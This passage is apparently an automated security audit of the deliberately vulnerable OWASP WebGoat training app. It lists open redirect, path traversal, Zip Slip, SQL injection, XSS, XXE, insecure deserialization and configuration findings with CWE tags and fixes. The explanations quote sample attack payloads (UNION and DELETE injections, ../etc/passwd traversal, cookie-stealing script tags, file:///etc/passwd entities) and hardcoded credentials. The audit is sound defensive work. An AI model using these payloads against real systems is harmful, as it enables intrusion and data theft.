- **Explanation**: The user-listing endpoints return `DisplayUser` objects constructed with hardcoded salt constants (`PASSWORD_SALT_SIMPLE` / `PASSWORD_SALT_ADMIN`), exposing password material (hashes derived from a static, source-visible salt) for all users to any caller of `/access-control/users`, which itself has no authorization check. An attacker can harvest these and crack hashes offline, since the salt is not per-user and is embedded in the source.

## src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java

### [HIGH] Open Redirect via unvalidated `url` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/openredirect/OpenRedirectRealRedirect.java:19-21`
- **CWE**: CWE-601
- **Evidence**:
```
@GetMapping("/OpenRedirect/realRedirect")
public ModelAndView real(@RequestParam("url") String url) {
  // Intentionally vulnerable: no validation
  return new ModelAndView("redirect:" + url);
}
```
- **Explanation**: The user-supplied `url` parameter is concatenated directly into the Spring `redirect:` view name with no validation against an allowlist. An attacker can craft a link such as `/OpenRedirect/realRedirect?url=https://evil.example.com/phish` causing the server to issue a 302 to an attacker-controlled site. Because the redirect originates from the trusted application's domain, it can be abused for phishing, malware distribution, and OAuth/token-leak attacks where the redirect URL is trusted.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java

### [HIGH] Path Traversal via `fullName` parameter in file upload
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUpload.java:39-44`
- **CWE**: CWE-22
- **Evidence**:
```java
public AttackResult uploadFileHandler(
    @RequestParam("uploadedFile") MultipartFile file,
    @RequestParam(value = "fullName", required = false) String fullName,
    @CurrentUsername String username) {
  return super.execute(file, fullName, username);
}
```
- **Explanation**: The user-controlled `fullName` parameter is passed unsanitized to `execute()` (in `ProfileUploadBase`), which uses it to construct the destination file path for the uploaded file. An attacker can supply a value like `../../../../../etc/passwd` or `..\\..\\webapps\\shell.jsp` to write the uploaded file to arbitrary locations on the server filesystem (arbitrary file write), potentially achieving remote code execution by overwriting configuration files or writing into web-served directories.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java

### [HIGH] Path Traversal in file upload via `fullName` parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadBase.java:51-53`
- **CWE**: CWE-22
- **Evidence**:
```
var uploadedFile = new File(uploadDirectory, fullName);
uploadedFile.createNewFile();
FileCopyUtils.copy(file.getBytes(), uploadedFile);
```
- **Explanation**: The `fullName` parameter is attacker-controlled and is used directly as the target filename without any canonicalization or validation. By supplying a value like `../../../../../etc/passwd` or `..\\..\\webapps\\app\\shell.jsp`, an attacker can create/overwrite arbitrary files outside the intended upload directory (e.g., overwriting configuration files, cron jobs, or deploying executable content). The `attemptWasMade()` check only detects the traversal after the file has already been written, so the malicious write still succeeds. The correct fix is to validate/canonicalize the resolved path against the upload directory *before* writing, or reject names containing path separators.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java

### [HIGH] Bypassable path traversal sanitization (blacklist `../` removal)
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadFix.java:43`
- **CWE**: CWE-22
- **Evidence**:
```java
return super.execute(file, fullName != null ? fullName.replace("../", "") : "", username);
```
- **Explanation**: The only defense against path traversal is a naive blacklist that removes the literal string `../`. This is trivially bypassed with inputs such as `....//....//etc/passwd` (which collapses to `../../` after replacement), `..%2F..%2F` (if decoded before use), or `..\..\` on Windows. An attacker can therefore write uploaded files to arbitrary locations on the server filesystem (e.g., overwriting configuration or writing webshell-like content), leading to remote code execution or file overwrite, depending on how `ProfileUploadBase.execute` resolves the destination path. A robust fix would normalize the path and verify it stays within the intended base directory (canonicalization + prefix check), rather than stripping sequences.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java

### [HIGH] Path Traversal in profile picture retrieval via encoded traversal sequences
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileUploadRetrieval.java:94-101`
- **CWE**: CWE-22
- **Evidence**:
```java
var queryParams = request.getQueryString();
if (queryParams != null && (queryParams.contains("..") || queryParams.contains("/"))) {
  return ResponseEntity.badRequest()
      .body("Illegal characters are not allowed in the query params");
}
...
var id = request.getParameter("id");
var catPicture =
    new File(catPicturesDirectory, (id == null ? RandomUtils.nextInt(1, 11) : id) + ".jpg");
```
- **Explanation**: The blacklist check operates on the raw query string, but `request.getParameter("id")` returns the URL-decoded value. An attacker can send `?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret` (or use `%2e%2e%5c` on Windows) so the raw string contains neither `..` nor `/`, while the decoded `id` becomes `../../path-traversal-secret`. The resulting `File` resolves outside `catPicturesDirectory`, and the file contents are returned in the HTTP response, allowing arbitrary file read on the server (e.g., reading `path-traversal-secret.jpg` or other files relative to the webgoat home directory). The check should instead canonicalize the resolved path and verify it stays within the intended directory.

## src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java

### [HIGH] Zip Slip — arbitrary file write via unsanitized ZIP entry names
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:79-81`
- **CWE**: CWE-22
- **Evidence**:
```java
ZipEntry e = entries.nextElement();
File f = new File(tmpZipDirectory.toFile(), e.getName());
InputStream is = zip.getInputStream(e);
Files.copy(is, f.toPath(), StandardCopyOption.REPLACE_EXISTING);
```
- **Explanation**: The ZIP entry name is used directly to construct the extraction path without validation or canonicalization. An attacker uploads a crafted ZIP containing an entry named e.g. `../../../../../../etc/passwd` (or `../../../webgoat/...` to overwrite application files). `new File(parent, name)` does not confine the result to the parent directory, so `Files.copy` writes outside the temp directory with the application's privileges, enabling arbitrary file overwrite/creation (RCE potential by overwriting config or startup files).

### [MEDIUM] Path traversal in uploaded file destination via attacker-controlled original filename
- **File**: `src/main/java/org/owasp/webgoat/lessons/pathtraversal/ProfileZipSlip.java:72-73`
- **CWE**: CWE-22
- **Evidence**:
```java
var uploadedZipFile = tmpZipDirectory.resolve(file.getOriginalFilename());
FileCopyUtils.copy(file.getBytes(), uploadedZipFile.toFile());
```
- **Explanation**: `file.getOriginalFilename()` is client-controlled and may contain path traversal sequences (e.g. `../../evil.zip`). `Path.resolve` with an absolute path even replaces the temp directory entirely. The attacker-controlled content is then written to an arbitrary filesystem location, allowing arbitrary file write/overwrite before the ZIP processing even occurs.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java

### [HIGH] Hardcoded credentials in source code
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:37-38`
- **CWE**: CWE-798
- **Evidence**:
```java
private static final Map<String, String> users =
    Map.of("webgoat", "webgoat", "admin", "admin", ATTACK_USERNAME, "apasswordfortom");
```
- **Explanation**: User credentials, including for the `admin` account, are hardcoded in the source. Anyone with access to the code (or the compiled artifact) obtains valid credentials for all accounts, including `admin`, allowing full authentication bypass for this endpoint.

### [LOW] Reflected exception message in error output
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/SpoofCookieAssignment.java:93`
- **CWE**: CWE-209
- **Evidence**:
```java
} catch (Exception e) {
  // for providing some instructive guidance, we won't return 4xx error here
  return failed(this).output(e.getMessage()).build();
}
```
- **Explanation**: The raw exception message from decoding an attacker-controlled cookie is returned in the response. Depending on the decoder implementation, this can leak internal details (stack-derived messages, library names, encoding internals) that aid an attacker in crafting a valid forged cookie.

## src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java

### [MEDIUM] Security token protected only by reversible, keyless obfuscation
- **File**: `src/main/java/org/owasp/webgoat/lessons/spoofcookie/encoders/EncDec.java:20-29`
- **CWE**: CWE-327
- **Evidence**:
```
String encoded = value.toLowerCase() + SALT;
encoded = revert(encoded);
encoded = hexEncode(encoded);
return base64Encode(encoded);
```
- **Explanation**: The "encoding" is just lowercase + append salt + reverse + hex + Base64 — all fully reversible transformations with no secret key. The salt is a static per-JVM string embedded in every produced token, so anyone who obtains one legitimate cookie can decode it, recover the salt (it is the first 10 characters after reversing the hex-decoded value), and then forge arbitrary cookie values (e.g., impersonate another user) by re-applying the same scheme. Any security decision based on this cookie can be bypassed; a proper construction would use an authenticated encryption scheme (e.g., AES-GCM) or an HMAC with a server-side secret key.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java

### [HIGH] SQL Injection via string-concatenated user input
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/advanced/SqlInjectionLesson6a.java:54`
- **CWE**: CWE-89
- **Evidence**:
```
query = "SELECT * FROM user_data WHERE last_name = '" + accountName + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `userid_6a` request parameter is concatenated directly into the SQL query and executed via `Statement.executeQuery()`. An attacker can supply input such as `Smith' union select userid,user_name,password,cookie,cookie,cookie,userid from user_system_data --` to bypass the `last_name` filter and extract arbitrary data from other tables (e.g., password hashes in `user_system_data`), or inject additional statements depending on the backend. The `unionQueryChecker` only detects UNION usage for lesson-scoring purposes and does not sanitize or block anything. The fix is to use a `PreparedStatement` with a bound parameter. Note: this is intentional in the WebGoat training app, but the code pattern itself is the vulnerability being demonstrated.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java

### [HIGH] SQL Injection in user-supplied query parameter
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:49`
- **CWE**: CWE-89
- **Evidence**:
```java
String query = "SELECT * FROM access_log WHERE action LIKE '%" + action + "%'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: The `action_string` request parameter is concatenated directly into the SQL query and executed via `Statement.executeQuery()`. An attacker can break out of the LIKE literal and append arbitrary SQL (e.g., `action_string=%' UNION SELECT ... --`), enabling data exfiltration from any table in the database, or destructive statements depending on driver capabilities. Even though this is a training lesson, the code path is a live, exploitable injection endpoint reachable via `POST /SqlInjection/attack10`. A `PreparedStatement` with a bound parameter would eliminate it.

### [LOW] Reflected exception message in response output (potential XSS)
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson10.java:79-82`
- **CWE**: CWE-79
- **Evidence**:
```java
.output(
    "<span class='feedback-negative'>"
        + e.getMessage()
        + "</span><br>"
        + output.toString())
```
(and similarly at line 91)
- **Explanation**: The raw `SQLException`/`Exception` message is embedded unescaped into the HTTP response output. If the exception message contains attacker-controlled content (e.g., fragments of the injected SQL payload echoed back by the database in the error text), it is rendered in the browser without HTML encoding, allowing reflected XSS via a crafted injection payload that produces an error containing HTML/JavaScript.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java

### [HIGH] SQL Injection via string concatenation into PreparedStatement
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson5b.java:45`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryString = "SELECT * From user_data WHERE Login_Count = ? and userid= " + accountName;
```
- **Explanation**: Although a `PreparedStatement` is used, the `userid` request parameter (`accountName`) is concatenated directly into the query string, so the statement is not parameterized. An attacker can supply `userid=1 or 1=1` (or `userid=1 UNION SELECT ...`) to bypass the `userid` condition, dump arbitrary rows from `user_data`, or, depending on the driver/database, execute stacked queries. The results are returned to the attacker in the HTTP response, making this an exploitable data-exfiltration vector. Only `login_count` is safely bound via `setInt`. The fix is to bind `accountName` as a second parameter (`userid = ?`) instead of concatenating it.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java

### [HIGH] SQL Injection in user-supplied query parameters
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:49-54`
- **CWE**: CWE-89
- **Evidence**:
```
String query =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
ResultSet results = statement.executeQuery(query);
```
- **Explanation**: `name` and `auth_tan` come directly from the HTTP request (`@RequestParam`) and are concatenated into the SQL string without parameterization. An attacker can submit `name = ' OR '1'='1` (or a UNION SELECT) to bypass authentication, dump arbitrary table data, or modify/exfiltrate database contents. Even in a training context, this endpoint is a live, exploitable injection point reachable by any authenticated WebGoat user.

### [HIGH] SQL Injection in logging function
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:137-142`
- **CWE**: CWE-89
- **Evidence**:
```
String logQuery =
    "INSERT INTO access_log (time, action) VALUES ('" + time + "', '" + action + "')";
...
statement.executeUpdate(logQuery);
```
- **Explanation**: The `action` parameter contains the raw user input from the main query (only single quotes are replaced with double quotes, which does not neutralize injection since the value is still placed inside a single-quoted SQL literal context — actually the replacement does break out of the quote, but attacker-controlled double quotes and SQL keywords remain). An attacker can inject via `name` a payload such as `x'); DELETE FROM employees; --` to execute arbitrary statements (INSERT/DELETE/UPDATE) through the log write, a second-order injection path.

### [MEDIUM] Reflected XSS via unescaped database output and exception messages
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson8.java:89,95,118`
- **CWE**: CWE-79
- **Evidence**:
```
.output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
...
table.append("<td>" + results.getString(i) + "</td>");
```
- **Explanation**: Exception messages (which can echo attacker-supplied SQL input) and database column values are returned in the response and rendered as HTML by the client without encoding. An attacker can inject `<script>` payloads via the `name`/`auth_tan` parameters (e.g., through a UNION SELECT producing HTML in a column, or via a SQL error message containing the payload) to execute JavaScript in the victim's browser session.

## src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java

### [HIGH] SQL Injection via string concatenation in user-controlled query
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:50-55`
- **CWE**: CWE-89
- **Evidence**:
```java
String queryInjection =
    "SELECT * FROM employees WHERE last_name = '"
        + name
        + "' AND auth_tan = '"
        + auth_tan
        + "'";
...
statement.execute(queryInjection);
```
- **Explanation**: The `name` and `auth_tan` request parameters are concatenated directly into a SQL statement executed with `statement.execute()`. An attacker can break out of the string literal and append arbitrary SQL (e.g., `name='; UPDATE employees SET salary=999999 WHERE auth_tan='3SL99A'--`), allowing unauthorized modification of the database (integrity violation), data exfiltration via UNION-based injection, or destructive statements. The fix is to use a `PreparedStatement` with bound parameters. (Note: this is an intentionally vulnerable lesson endpoint in OWASP WebGoat, but the weakness is real in the code as shown.)

### [LOW] Reflected XSS via unescaped SQL exception message
- **File**: `src/main/java/org/owasp/webgoat/lessons/sqlinjection/introduction/SqlInjectionLesson9.java:86-88`
- **CWE**: CWE-79
- **Evidence**:
```java
return failed(this)
    .output("<br><span class='feedback-negative'>" + e.getMessage() + "</span>")
    .build();
```
- **Explanation**: The raw SQL exception message is embedded into HTML output without encoding. Since the exception message can reflect parts of attacker-supplied input (e.g., from the injected query echoed in an HSQLDB error), an attacker can inject markup/script that is rendered in the victim's browser, enabling reflected XSS. The message should be HTML-escaped before inclusion in output.

## src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java

### [HIGH] Insecure Deserialization via XStream (RCE)
- **File**: `src/main/java/org/owasp/webgoat/lessons/vulnerablecomponents/VulnerableComponentsLesson.java:42`
- **CWE**: CWE-502
- **Evidence**:
```
XStream xstream = new XStream();
...
contact = (Contact) xstream.fromXML(payload);
```
- **Explanation**: User-controlled `payload` is deserialized by XStream with no security framework configured (`XStream.setupDefaultSecurity` / `allowTypes` not called). XStream deserialization of untrusted data enables arbitrary object instantiation via gadget chains (e.g., CVE-2013-7285-style `DynamicProxy`/`EventHandler` chains), leading to remote code execution on the server. The string sanitization at lines 34–40 only strips whitespace/`+` characters and does not prevent malicious class elements like `dynamic-proxy` or known gadget classes. An attacker submits a crafted XML payload containing a gadget chain to achieve RCE.

## src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java

### [HIGH] Reflected XSS via unencoded user input in HTTP response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xss/CrossSiteScriptingLesson5a.java:65`
- **CWE**: CWE-79
- **Evidence**:
```
cart.append("<p>We have charged credit card:" + field1 + "<br />");
...
.output(cart.toString())
```
- **Explanation**: The attacker-controlled request parameter `field1` is concatenated directly into an HTML string and returned in the response body (`output(cart.toString())`) without any HTML encoding or output escaping. A victim who is tricked into visiting `/CrossSiteScripting/attack5a?QTY1=1&QTY2=0&QTY3=0&QTY4=0&field1=<script>alert(document.cookie)</script>&field2=x` will have the injected script executed in their browser in the context of the application, allowing session/cookie theft or actions performed as the victim. The `XSS_PATTERN` check only blocks `<script>alert(...)</script>` in `field2` and only matches that exact pattern, so it is trivially bypassed (e.g., `<img src=x onerror=alert(1)>` in `field1`), confirming the sanitization is ineffective.

## src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java

### [HIGH] XML External Entity (XXE) injection in user-supplied XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/BlindSendFileAssignment.java:79`
- **CWE**: CWE-611
- **Evidence**:
```java
Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The raw request body (`commentStr`) is parsed as XML without disabling external entities/DTDs (the `false` flag passed to `parseXml` leaves external entity resolution enabled, as confirmed by the lesson's design where the XXE is used to exfiltrate `secret.txt` to WebWolf). An attacker submits XML containing an external entity (e.g., `<!ENTITY xxe SYSTEM "file://.../secret.txt">` or an external DTD hosted on their server) to read arbitrary local files or perform blind out-of-band data exfiltration (SSRF/file disclosure). Impact: arbitrary file read on the server and SSRF from the WebGoat host.

## src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java

### [HIGH] XML External Entity (XXE) injection in XML parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/CommentsCache.java:68-83`
- **CWE**: CWE-611
- **Evidence**:
```java
      var xif = XMLInputFactory.newInstance();

      // TODO fix me disabled for now.
      if (securityEnabled) {
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_DTD, ""); // Compliant
        xif.setProperty(XMLConstants.ACCESS_EXTERNAL_SCHEMA, ""); // compliant
      }

      var xsr = xif.createXMLStreamReader(new StringReader(xml));
```
- **Explanation**: External entity/DTD access is only restricted when the `securityEnabled` flag is true. When called with `securityEnabled=false` (the "disabled for now" path), the parser accepts attacker-supplied XML containing external entities. An attacker posting a comment can supply a DOCTYPE with an external entity to read arbitrary files from the server (e.g., `file:///etc/passwd`), perform SSRF against internal services via `http://` entities, or cause denial of service via entity expansion (billion laughs). The fix is to unconditionally set `ACCESS_EXTERNAL_DTD` and `ACCESS_EXTERNAL_SCHEMA` to empty, and additionally disable DTD support entirely (`SUPPORT_DTD`, `false`).

## src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java

### [HIGH] XML External Entity (XXE) injection in XML comment parsing
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:60`
- **CWE**: CWE-611
- **Evidence**:
```java
if (null != contentType && contentType.contains(MediaType.APPLICATION_XML_VALUE)) {
  try {
    Comment comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint accepts attacker-controlled XML in the request body and passes it to `comments.parseXml(commentStr, false)`. The `false` flag disables secure processing (external entities/DTDs are not disabled), so an attacker can submit a payload like `<?xml version="1.0"?><!DOCTYPE comment [<!ENTITY xxe SYSTEM "file:///">]><comment><text>&xxe;</text></comment>` with `Content-Type: application/xml`. The entity is resolved server-side and the file contents are reflected back in the comment text (and via `checkSolution`), enabling local file disclosure and potentially SSRF/internal port scanning via `http://` entities.

### [LOW] Verbatim exception stack trace returned in response
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/ContentTypeAssignment.java:66-67`
- **CWE**: CWE-209
- **Evidence**:
```java
String error = ExceptionUtils.getStackTrace(e);
attackResult = failed(this).feedback("xxe.content.type.feedback.xml").output(error).build();
```
- **Explanation**: Full internal exception stack traces (including parser internals, file paths, and library versions) are returned directly in the HTTP response, giving attackers information useful for fingerprinting the server and refining injection payloads.

## src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java

### [HIGH] XML External Entity (XXE) Injection
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:54`
- **CWE**: CWE-611
- **Evidence**:
```
var comment = comments.parseXml(commentStr, false);
```
- **Explanation**: The endpoint parses fully attacker-controlled XML (`@RequestBody String commentStr`) with external entity processing enabled (the `false` flag disables secure processing, per the lesson design). An attacker can supply a DOCTYPE with external entities (e.g., `<!ENTITY xxe SYSTEM "file:///etc/passwd">`) to read local files, perform SSRF against internal services, or cause denial of service via entity expansion ("billion laughs"). The parsed content is reflected back through the comment text and the success/failure response, enabling exfiltration of file contents.

### [LOW] Verbatim Exception Stack Trace Returned to Client
- **File**: `src/main/java/org/owasp/webgoat/lessons/xxe/SimpleXXE.java:60-62`
- **CWE**: CWE-209
- **Evidence**:
```
error = ExceptionUtils.getStackTrace(e);
...
return failed(this).output(error).build();
```
- **Explanation**: Raw exception stack traces (including internal class names, file paths, and parser errors that may echo resolved entity/file content) are returned directly in the HTTP response, aiding attackers in fingerprinting the application and exfiltrating data during XXE attacks.

## src/main/java/org/owasp/webgoat/webwolf/FileServer.java

### [HIGH] Path traversal in file upload via attacker-controlled filename
- **File**: `src/main/java/org/owasp/webgoat/webwolf/FileServer.java:91`
- **CWE**: CWE-22
- **Evidence**:
```java
var destinationFile = destinationDir.toPath().resolve(multipartFile.getOriginalFilename());
Files.deleteIfExists(destinationFile);
Files.copy(is, destinationFile);
```
- **Explanation**: `multipartFile.getOriginalFilename()` is fully attacker-controlled (the filename in the multipart part header) and is used unvalidated in `Path.resolve()`. A filename like `../../../../etc/passwd` or `../../../webapps/app/shell.jsp` resolves outside the per-user directory, letting an authenticated user overwrite or create arbitrary files writable by the application process anywhere on the filesystem. `Files.deleteIfExists()` also allows deleting arbitrary files. The code never calls `getFilename()`/normalization check or rejects path separators. Impact: arbitrary file write/delete, potentially remote code execution (e.g., overwriting config or web content).

## src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java

### [MEDIUM] Unauthenticated file server exposes all uploaded files (broken access control)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/MvcConfiguration.java:25`
- **CWE**: CWE-282 (or CWE-862)
- **Evidence**:
```
registry.addResourceHandler("/files/**").addResourceLocations("file:///" + fileLocation + "/");
```
- **Explanation**: The `/files/**` resource handler serves the entire contents of the file-server directory (`webwolf.fileserver.location`) as static resources, with no authentication or per-user authorization applied. Any user (including unauthenticated attackers) can retrieve files uploaded by other users by guessing or enumerating filenames under `/files/`, leading to information disclosure of other users' uploaded data. Additionally, because the handler maps to a filesystem location via `file:///`, path-encoded traversal attempts against the resource location should be verified, but the primary concrete weakness is the missing access control on user-uploaded content.

## src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java

### [HIGH] Passwords stored/compared without hashing (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:85`
- **CWE**: CWE-256 / CWE-916
- **Evidence**:
```
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs plaintext password comparison, meaning passwords are stored in cleartext and exposed if the user store is leaked; it is explicitly deprecated by Spring Security as insecure.

### [MEDIUM] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:47`
- **CWE**: CWE-352
- **Evidence**:
```
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, an attacker can craft a cross-site request that performs state-changing actions as an authenticated victim, e.g. POST `/files` or `/requests` (which are also `permitAll`), or any authenticated endpoint, using the victim's session cookie.

### [MEDIUM] Unauthenticated file upload endpoint
- **File**: `src/main/java/org/owasp/webgoat/webwolf/WebSecurityConfig.java:44`
- **CWE**: CWE-434 / CWE-306
- **Evidence**:
```
auth.requestMatchers(HttpMethod.POST, "/files", "/requests").permitAll();
```
- **Explanation**: Anyone can POST to `/files` without authentication, allowing arbitrary unauthenticated file uploads to the server (combined with the `GET /files/**` permitAll, uploaded content is also publicly retrievable), enabling storage abuse and potentially hosting of malicious content (phishing/malware) on the server's domain.

## src/main/java/org/owasp/webgoat/webwolf/user/UserService.java

_No vulnerabilities found._

## src/main/resources/application-webgoat.properties

### [HIGH] Sensitive Actuator endpoints exposed without restriction
- **File**: `src/main/resources/application-webgoat.properties:82`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```
management.endpoints.web.exposure.include=env, health,configprops
management.endpoint.health.show-details=always
```
- **Explanation**: Exposing the `env` and `configprops` actuator endpoints over the web discloses the full application configuration, including environment variables and property values such as the OAuth client secret (`WEBGOAT_OAUTH_CLIENTSECRET`), keystore password (`WEBGOAT_KEYSTORE_PASSWORD`), and database connection details. Any user who can reach the application (it binds to 0.0.0.0 in Docker per the comments) can retrieve these secrets via `/actuator/env` and `/actuator/configprops`.

### [MEDIUM] Stack traces always included in error responses
- **File**: `src/main/resources/application-webgoat.properties:1`
- **CWE**: CWE-209 (Generation of Error Message Containing Sensitive Information)
- **Evidence**:
```
spring.web.error.include-stacktrace=always
```
- **Explanation**: Forcing stack traces in all error responses leaks internal class names, file paths, framework versions, and potentially sensitive data (e.g., SQL fragments, parameter values) to any user who triggers an error, aiding further attacks.

### [LOW] Hardcoded default keystore password
- **File**: `src/main/resources/application-webgoat.properties:14`
- **CWE**: CWE-798 (Use of Hard-coded Credentials)
- **Evidence**:
```
server.ssl.key-store-password=${WEBGOAT_KEYSTORE_PASSWORD:password}
```
- **Explanation**: The TLS keystore password defaults to the well-known value `password` and the keystore ships in the classpath (`classpath:goatkeystore.pkcs12`). If TLS is enabled without overriding the environment variable, anyone with the (public) JAR can extract the private key, enabling impersonation of the server.

### [LOW] TLS disabled by default
- **File**: `src/main/resources/application-webgoat.properties:16`
- **CWE**: CWE-319 (Cleartext Transmission of Sensitive Information)
- **Evidence**:
```
server.ssl.enabled=${WEBGOAT_SSLENABLED:false}
```
- **Explanation**: HTTPS is off unless explicitly enabled, so sessions, credentials, and lesson data are transmitted in cleartext by default and are vulnerable to interception.

## src/main/resources/lessons/jwt/js/jwt-refresh.js

### [LOW] Hardcoded credentials in client-side code
- **File**: `src/main/resources/lessons/jwt/js/jwt-refresh.js:10`
- **CWE**: CWE-798
- **Evidence**:
```
data: JSON.stringify({user: user, password: "bm5nhSkxCXZkKRy4"})
```
- **Explanation**: The password for user `Jerry` is hardcoded in JavaScript shipped to the browser. Anyone can view the page source and obtain valid credentials, allowing authentication as that user. Credentials must never be embedded in client-side code; the server should authenticate users without exposing secrets in static assets.

## src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js

### [HIGH] XSS via jQuery `.html()` rendering of server-controlled feedback/output
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:171-182`
- **CWE**: CWE-79
- **Evidence**:
```
renderFeedback: function (feedback) {
    var s = this.removeSlashesFromJSON(feedback);
    this.$curFeedback.html(polyglot.t(s) || "");
    ...
renderOutput: function (output) {
    var s = this.removeSlashesFromJSON(output);
    this.$curOutput.html(polyglot.t(s) || "");
```
- **Explanation**: The `feedback` and `output` values returned by the server (which in a lesson context include user-supplied input echoed back, e.g. attack parameters) are inserted into the DOM with `.html()`, so any HTML/script content is executed in the user's browser. The `removeSlashesFromJSON` helper actively strips backslash escapes (`\x` → `x`), defeating any server-side escaping that relies on backslash-encoding (e.g. escaped quotes/`<`), making it easier to break out of encoded output and inject markup. An attacker who can get a victim to submit a crafted value (or via stored lesson content) achieves session-stealing/act-as-user XSS.

### [MEDIUM] Reflected content rendered as HTML on AJAX error responses
- **File**: `src/main/resources/webgoat/static/js/goatApp/view/LessonContentView.js:154-158`
- **CWE**: CWE-79
- **Evidence**:
```
onErrorResponse: function (data, b, c) {
    console.error(data);
	if (data.status == 403) {
		this.renderFeedback(data.responseText);
	}
```
- **Explanation**: The raw `responseText` of a failed AJAX request is passed to `renderFeedback`, which injects it via `.html()`. If any endpoint (including proxied/attacker-influenced responses or error pages containing reflected input) returns HTML in a 403 body, it is executed in the user's session, enabling XSS via a crafted request that triggers a 403 with attacker-controlled content.
